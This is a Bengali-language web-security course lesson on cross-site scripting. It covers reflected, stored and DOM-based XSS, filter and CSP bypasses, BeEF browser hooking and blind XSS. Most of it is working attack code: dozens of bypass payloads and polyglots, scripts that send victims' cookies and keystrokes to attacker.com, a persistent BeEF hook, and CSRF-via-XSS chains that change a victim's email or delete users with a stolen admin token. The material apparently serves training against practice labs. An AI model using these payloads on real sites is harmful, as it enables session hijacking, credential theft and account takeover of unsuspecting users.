# ক্লাস ১০: XSS Mastery — Reflected/Stored/DOM, Filter Bypass, CSP Bypass 🎭

> **লেভেল:** Intermediate | **সময়:** ৪ ঘণ্টা | **পূর্বশর্ত:** JavaScript basics, HTTP, ক্লাস ০৩

---

## 🎯 এই ক্লাসে যা শিখব

- XSS এর ৩ প্রকার ও পার্থক্য
- Reflected XSS — practical exploitation
- Stored XSS — persistent attacks
- DOM-based XSS — client-side injection
- Filter bypass techniques (100+ payloads)
- CSP (Content Security Policy) bypass
- BeEF — Browser Exploitation Framework
- XSS → Account takeover chain
- XSS → CSRF chaining
- Blind XSS (XSS Hunter)

---

## 📖 XSS কীভাবে কাজ করে?

```javascript
// Vulnerable code:
document.getElementById("output").innerHTML = location.search;
// URL: ?name=<script>alert(1)</script>
// → Script execute হয় ভিকটিমের browser-এ!

// XSS কেন dangerous?
// 1. Session cookie steal → Account takeover
// 2. Keylogger → Password capture
// 3. Screenshot → Privacy violation
// 4. Redirect → Phishing
// 5. Cryptomining → Resource hijack
// 6. Defacement → Reputation damage
```

---

## 1️⃣ Reflected XSS

```javascript
// URL parameter → HTML-এ reflect হয় (sanitize ছাড়া)
// Server-side: echo $_GET['search'];

// Basic test payloads:
"><script>alert(document.cookie)</script>
'><script>alert(1)</script>
"><img src=x onerror=alert(1)>
"><svg onload=alert(1)>
javascript:alert(1)

// Context matters! কোথায় inject হচ্ছে?

// Context 1: HTML body
<p>Your search: USER_INPUT </p>
// Payload: <script>alert(1)</script>

// Context 2: HTML attribute
<input value="USER_INPUT">
// Payload: " onmouseover="alert(1)
// Result: <input value="" onmouseover="alert(1)">

// Context 3: JavaScript string
var query = 'USER_INPUT';
// Payload: '; alert(1); //
// Result: var query = ''; alert(1); //';

// Context 4: JavaScript string (double quote)
var query = "USER_INPUT";
// Payload: "; alert(1); //

// Context 5: URL href
<a href="USER_INPUT">Click</a>
// Payload: javascript:alert(1)

// Context 6: URL in JS
var url = 'USER_INPUT';
window.location = url;
// Payload: javascript:alert(1)
```

---

## 2️⃣ Stored XSS

```javascript
// Database-এ payload store হয়, সব visitor-এ execute হয়
// Example: Comment, profile name, product review, chat message

// Classic stored XSS:
// Comment box-এ submit করুন:
<script>
// Session cookie পাঠান attacker-এর server-এ
document.write('<img src="http://attacker.com/steal?c=' +
    encodeURIComponent(document.cookie) + '" width=0 height=0>');
</script>

// More stealth (no visible element):
<script>
fetch('https://attacker.com/log?data=' +
    btoa(document.cookie + '|' + document.location));
</script>

// Keylogger (stored XSS on login page = game over!)
<script>
document.addEventListener('keypress', function(e) {
    fetch('https://attacker.com/keys?k=' + e.key);
});
</script>

// Admin panel-এ stored XSS → Admin compromise
// Submit profile picture filename: <img src=x onerror="...">
// Admin views moderation queue → XSS fires as admin!
```

---

## 3️⃣ DOM-based XSS

```javascript
// Server নয়, client-side JavaScript vulnerable
// Source → JavaScript reads user-controlled data
// Sink → JavaScript writes to dangerous function

// Common Sources (user-controlled):
// location.search, location.hash, location.href
// document.referrer, window.name
// localStorage, sessionStorage

// Common Sinks (dangerous):
// innerHTML, outerHTML, document.write()
// eval(), setTimeout(), setInterval()
// element.src, element.href

// Example 1: location.hash
// Site code:
document.getElementById("msg").innerHTML = location.hash.slice(1);
// URL: https://site.com/page#<img src=x onerror=alert(1)>
// → XSS fires!

// Example 2: location.search → eval
var params = new URLSearchParams(location.search);
var input = params.get("code");
eval(input); // NEVER DO THIS
// URL: ?code=alert(document.cookie)

// Example 3: Angular template injection (AngularJS 1.x)
{
  {
    constructor.constructor("alert(1)")();
  }
}
// AngularJS interpolates {{ }} → code execution

// DOM XSS testing tools:
// - DOM Invader (built into Burp Pro browser)
// - DOMPurify bypass payloads
// - Chrome DevTools → Sources → Search

// How to find DOM XSS:
// 1. View source → search for: location, hash, search, referrer
// 2. Find where these values go
// 3. Is there a dangerous sink?
```

---

## 🚫 Filter Bypass Techniques

```javascript
// ══════════════════════════════════════
// BASIC FILTER BYPASS
// ══════════════════════════════════════

// Filter: <script> blocked
// Bypass: Use event handlers
<img src=x onerror=alert(1)>
<body onload=alert(1)>
<svg onload=alert(1)>
<input autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<video src=1 onerror=alert(1)>
<audio src=1 onerror=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>

// Filter: "alert" blocked
// Bypass: Alternative functions
<script>confirm(1)</script>
<script>prompt(1)</script>
<script>console.log(1)</script>  // visible in DevTools
<script>eval('ale'+'rt(1)')</script>
<script>window['al'+'ert'](1)</script>
<script>setTimeout('alert(1)',0)</script>

// Filter: Quotes blocked
<img src=x onerror=alert(1)>   // no quotes needed
<svg onload=&#97;&#108;&#101;&#114;&#116;&#40;1&#41;>  // HTML entities

// Filter: Parentheses blocked
<img src=x onerror=alert`1`>   // template literals

// Filter: Spaces blocked
<img/src=x/onerror=alert(1)>
<img	src=x	onerror=alert(1)>   // tab characters

// ══════════════════════════════════════
// ENCODING BYPASS
// ══════════════════════════════════════

// HTML entity encode
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>

// JavaScript Unicode escape
<script>\u0061lert(1)</script>   // ← a == \u0061

// Hex in href
<a href="&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;:alert(1)">

// Double encode (if double-decoding happens)
%253Cscript%253E  → decode → %3Cscript%3E → decode → <script>

// ══════════════════════════════════════
// CONTEXT-SPECIFIC BYPASS
// ══════════════════════════════════════

// In HTML comment:
<!-- USER_INPUT -->
// Payload: --><script>alert(1)</script><!--

// In <title>:
<title>USER_INPUT</title>
// Payload: </title><script>alert(1)</script>

// In CSS:
<style>body { color: USER_INPUT }</style>
// Payload: red}</style><script>alert(1)</script><style>{

// In JSON response that goes to innerHTML:
{"name": "</script><script>alert(1)</script>"}

// ══════════════════════════════════════
// POLYGLOT PAYLOADS (work in multiple contexts)
// ══════════════════════════════════════
// XSS polyglot:
javascript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

// Another:
'"><img src=x onerror=alert(1)><'"><\
```

---

## 🛡️ CSP Bypass

```javascript
// Content-Security-Policy header limits what scripts run

// Check CSP:
curl -I https://target.com | grep -i "content-security-policy"
// Example CSP: script-src 'self' https://trusted.cdn.com

// ══════════════════════════════════════
// BYPASS 1: CSP allows 'unsafe-inline'
// ══════════════════════════════════════
// CSP: script-src 'unsafe-inline' 'self'
// → Inline scripts work normally!
<script>alert(1)</script>

// ══════════════════════════════════════
// BYPASS 2: Angular + CSP
// ══════════════════════════════════════
// CSP: script-src cdn.angular.com 'nonce-xxx'
// Angular is allowed → inject Angular template!
{{constructor.constructor('alert(1)')()}}

// ══════════════════════════════════════
// BYPASS 3: JSONP endpoint
// ══════════════════════════════════════
// CSP: script-src 'self' trusted-site.com
// trusted-site.com has JSONP: /callback?callback=payload
<script src="https://trusted-site.com/callback?callback=alert(1)"></script>

// ══════════════════════════════════════
// BYPASS 4: Script gadgets
// ══════════════════════════════════════
// DOM-based: inject into trusted script execution
// Find gadget: attribute that executes code
<div data-template="<script>alert(1)</script>">

// ══════════════════════════════════════
// BYPASS 5: nonce leak
// ══════════════════════════════════════
// CSP: script-src 'nonce-randomvalue123'
// If nonce is visible in response, use it!
<script nonce="randomvalue123">alert(1)</script>

// CSP evaluator: csp-evaluator.withgoogle.com
// CSP scanner: https://github.com/nicktindall/csp-scanner
```

---

## 🥩 BeEF — Browser Exploitation Framework

```bash
# Install
sudo apt install beef-xss -y
# Start
sudo beef-xss

# Default credentials: admin:beef
# Dashboard: http://127.0.0.1:3000/ui/panel

# Hook URL: http://LHOST:3000/hook.js

# Inject hook in XSS payload:
<script src="http://LHOST:3000/hook.js"></script>

# Persistent hook:
<script>
setInterval(function() {
    var s = document.createElement('script');
    s.src = 'http://LHOST:3000/hook.js';
    document.head.appendChild(s);
}, 5000);
</script>

# BeEF modules (after victim hooked):
# - Get cookie (JS accessible)
# - Get screenshot
# - Keylogger
# - Redirect browser
# - Social engineering (fake login popup)
# - Port scan (victim's internal network!)
# - Webcam snap
# - Geo-location
# - Create clickjacking page

# BeEF + Metasploit integration:
# BeEF → Metasploit bridge → Browser exploits
# Extensions → Metasploit → Enable
```

---

## 🔗 XSS → Account Takeover Chain

```javascript
// Step 1: Find stored XSS (e.g., profile bio)
// Step 2: Craft cookie stealing payload

var xss_payload = `
<script>
(function() {
    var xhr = new XMLHttpRequest();
    xhr.open('GET', 'https://attacker.com/steal?cookie=' +
        encodeURIComponent(document.cookie) +
        '&url=' + encodeURIComponent(location.href));
    xhr.send();
})();
</script>`;

// Step 3: Get victim's session cookie
// attacker.com server log-এ দেখুন:
// GET /steal?cookie=session=abc123def456&url=https://target.com/dashboard

// Step 4: Set cookie in browser
// DevTools → Application → Cookies → Add: session=abc123def456
// Reload → You are now logged in as victim!

// ══════════════════════════════════════
// XSS → CSRF CHAIN
// ══════════════════════════════════════
// Even if HttpOnly cookie (JS can't read),
// CSRF via XSS still works!

<script>
// Change victim's email (CSRF via XSS)
var xhr = new XMLHttpRequest();
xhr.open('POST', '/account/change-email', true);
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.withCredentials = true;  // send session cookie automatically!
xhr.send('email=attacker@evil.com');
</script>

// ══════════════════════════════════════
// XSS → ADMIN PANEL COMPROMISE
// ══════════════════════════════════════
<script>
// Read admin CSRF token
fetch('/admin/dashboard')
    .then(r => r.text())
    .then(html => {
        var token = html.match(/csrf_token['"]\s*value=['"]([^'"]+)/)[1];
        // Use token to perform admin action
        return fetch('/admin/delete-user', {
            method: 'POST',
            headers: {'Content-Type': 'application/x-www-form-urlencoded'},
            body: 'csrf_token=' + token + '&user_id=2'
        });
    });
</script>
```

---

## 🌑 Blind XSS (XSS Hunter)

```bash
# XSS fires somewhere you can't see (admin panel, email, log viewer)
# XSS Hunter: https://xsshunter.com (or self-host)

# Setup:
git clone https://github.com/mandatoryprogrammer/xsshunter
cd xsshunter

# Your payload (all-in-one):
"><script src="https://your-xsshunter.com/YOURTAG"></script>

# When it fires, XSS Hunter sends you:
# - Screenshot of the page
# - Cookies available to JS
# - URL of page
# - Browser/OS info
# - DOM structure

# Common places blind XSS fires:
# - Contact form → admin views messages
# - Change username → admin views users list
# - Feedback → support dashboard
# - Bug report → internal tracker
# - HTTP headers (User-Agent, Referer) → log viewer
# - Filename in upload → admin views uploads

# In User-Agent header:
# burp request → change User-Agent to:
"><script src="https://your-xsshunter.com/YOURTAG"></script>

# In filename:
"><svg onload=$.getScript('//your-xsshunter.com/')>.jpg
```

---

## 🎩 Pro Tips

```javascript
// Tip 1: Content type matters
// application/json response → innerHTML দিলে XSS
// Check: Content-Type: text/html → XSS possible
//        Content-Type: application/json → XSS not triggered (usually)

// Tip 2: XSS via file upload (SVG)
// Upload an SVG file:
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.cookie)</script>
</svg>

// Tip 3: DOM XSS finding in JS files
// Search for dangerous patterns:
grep -r "innerHTML\|outerHTML\|eval\|document.write\|location.hash\|location.search" *.js

// Tip 4: XSS in JSON stored as text
// If JSON is displayed with innerHTML:
{"name": "<img src=x onerror=alert(1)>"}

// Tip 5: Browser-specific XSS
// Firefox only:
<x onclick=alert(1) style="display:block">click</x>
// IE only:
<xml id=x><a href="&#x6A;avascript:alert(1)">click</xml>

// Tip 6: Mutation XSS (mXSS)
// Some sanitizers create XSS when re-parsing HTML
// DOMPurify bypass: <svg><p><style><g title="</style><img src=x onerror=alert(1)>">
```

---

## ✅ চেকলিস্ট

- [ ] Reflected XSS খুঁজেছি ও cookie steal করেছি
- [ ] Stored XSS submit করেছি (DVWA/bWAPP)
- [ ] DOM-based XSS in `location.hash` খুঁজেছি
- [ ] ৫+ filter bypass payload জানি
- [ ] CSP header analyze করতে পারি
- [ ] BeEF দিয়ে victim browser hook করেছি
- [ ] XSS → Account Takeover chain করেছি
- [ ] PortSwigger XSS Labs সব complete করেছি
